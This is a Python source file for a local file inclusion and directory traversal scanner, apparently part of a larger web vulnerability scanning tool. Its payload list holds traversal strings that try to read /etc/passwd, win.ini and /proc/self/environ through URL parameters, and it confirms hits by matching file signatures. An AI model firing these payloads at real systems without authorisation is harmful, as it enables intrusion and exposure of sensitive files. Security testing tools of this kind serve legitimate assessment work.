import asyncio
from rich.console import Console
from urllib.parse import urlparse, parse_qs, urlencode
from core.requester import Requester

console = Console()

class FileInclusionScanner:
    """
    Local File Inclusion (LFI) & Directory Traversal Scanner.
    Attempts to read system files via vulnerable parameters.
    """
    def __init__(self, requester: Requester):
        self.requester = requester
        self.vulns = []
        # Params often used for file loading
        self.vuln_params = ["file", "path", "doc", "document", "folder", "root", "page", "view", "template", "include"]
        
        self.payloads = [
            "../../../../etc/passwd", # Linux Basic
            "../../../../../../etc/passwd", # Deep
            "/etc/passwd", # Absolute
            "..\\..\\..\\..\\windows\\win.ini", # Windows
            "c:\\windows\\win.ini",
            "/proc/self/environ" # Proc
        ]

    async def run(self, url: str):
        if "?" not in url: return []
        
        console.print(f"[cyan]📂 [Phase 7.2] LFI & Directory Traversal Scanner...[/cyan]")
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if not params: return []
        
        found = False
        
        for param in params:
             if any(vp in param.lower() for vp in self.vuln_params):
                  console.print(f"   [yellow]Testing LFI on parameter:[/yellow] {param}")
                  
                  for payload in self.payloads:
                      new_params = params.copy()
                      new_params[param] = payload
                      new_query = urlencode(new_params, doseq=True)
                      test_url = parsed._replace(query=new_query).geturl()
                      
                      res = await self.requester.get_text(test_url)
                      if res.get("success"):
                          text = res.get("text", "")
                          
                          # Signatures
                          if "root:x:0:0" in text:
                               console.print(f"   [bold red]!!! LFI CONFIRMED (/etc/passwd) !!![/bold red]")
                               self.vulns.append(f"LFI Detected (/etc/passwd) at {param}")
                               found = True
                               break
                          
                          if "[extensions]" in text or "[fonts]" in text:
                               console.print(f"   [bold red]!!! LFI CONFIRMED (win.ini) !!![/bold red]")
                               self.vulns.append(f"LFI Detected (Windows System File) at {param}")
                               found = True
                               break
                               
        if not found:
             console.print("   [dim]No LFI signatures found.[/dim]")
        
        return self.vulns
